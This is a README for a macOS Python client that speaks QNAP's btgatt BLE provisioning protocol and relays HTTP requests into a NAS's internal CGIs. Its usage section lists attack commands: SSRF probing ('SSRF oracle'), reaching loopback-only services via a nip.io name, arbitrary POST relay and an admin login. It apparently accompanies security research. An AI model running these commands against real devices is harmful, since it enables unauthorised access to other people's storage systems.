# Host-side BLE client for QNAP `btgatt`

Check out the full write-up and walkthrough on my blog.

https://www.mustafadur.com/blog/qnap/

Talk to the QNAP **BLE provisioning server** (`/usr/sbin/btgatt`) running inside
the QTS guest, from macOS, over Bluetooth Low Energy. The client performs
`btgatt`'s v3 encrypted handshake (X25519 + AES‑256‑GCM) and sends proxied HTTP
requests to QTS's internal CGIs — the same thing the official mobile app does
when it provisions a NAS over Bluetooth.


## Files

| File | What it is |
|---|---|
| `btgatt.py` | Library: the v3 crypto + GATT transport (`BtgattSession`, `connect()`). |
| `cli.py` | Command line: `scan`, `dump`, `get`, `login`, `proxy`, `raw`. |
| `relay_echo_server.py` | Demo server that returns data through the relay's `forms` channel. |
| `validate_crypto.py` | Self-test: reproduces the Go server's test vectors byte-for-byte. |
| `requirements.txt` | `bleak` (CoreBluetooth) + `cryptography` (X25519, AES‑GCM). |

## Setup

```sh
cd tools/ble
python3 -m venv .venv
. .venv/bin/activate
pip install -r requirements.txt
python validate_crypto.py        # expect: ALL VECTORS MATCH
```

## Usage

Make sure `btgatt` is advertising in the guest first (see the doc above — it
advertises as `TS-233_<hostname>`, e.g. `TS-233_NAS52B971`).

```sh
# Is it advertising? List nearby BLE peripherals:
python cli.py scan

# Connect and dump its GATT table (services + characteristics):
python cli.py dump

# Handshake + a proxied GET to a QTS CGI (prints the decrypted HTTP response):
python cli.py get cgi-bin/authLogin.cgi

# Full pairing + login handshake against authLogin.cgi:
python cli.py login --user admin --password Qnap1234

# Drive the captive-portal proxy path: detect
# registers the target host, then relay fetches it. Default target is the
# QTS service at http://192.168.68.50:8080/.
python cli.py proxy

# Reach a loopback-only service through a name that resolves to 127.0.0.1
# inside the NAS:
python cli.py proxy http://127.0.0.1.nip.io:8080/

# Probe only (SSRF oracle), or reuse a prior detect from the same BLE address:
python cli.py proxy --detect-only http://192.168.68.50:8080/
python cli.py proxy --relay-only http://192.168.68.50:8080/

# Relay an arbitrary method/body:
python cli.py proxy --method POST --post-data 'user=a&pwd=b' \
  http://192.168.68.50:8080/cgi-bin/authLogin.cgi

# Send an arbitrary request dict (verifyID is filled in for you):
python cli.py raw '{"urlPath":"cgi-bin/authLogin.cgi","method":"GET","needHeader":1}'
```
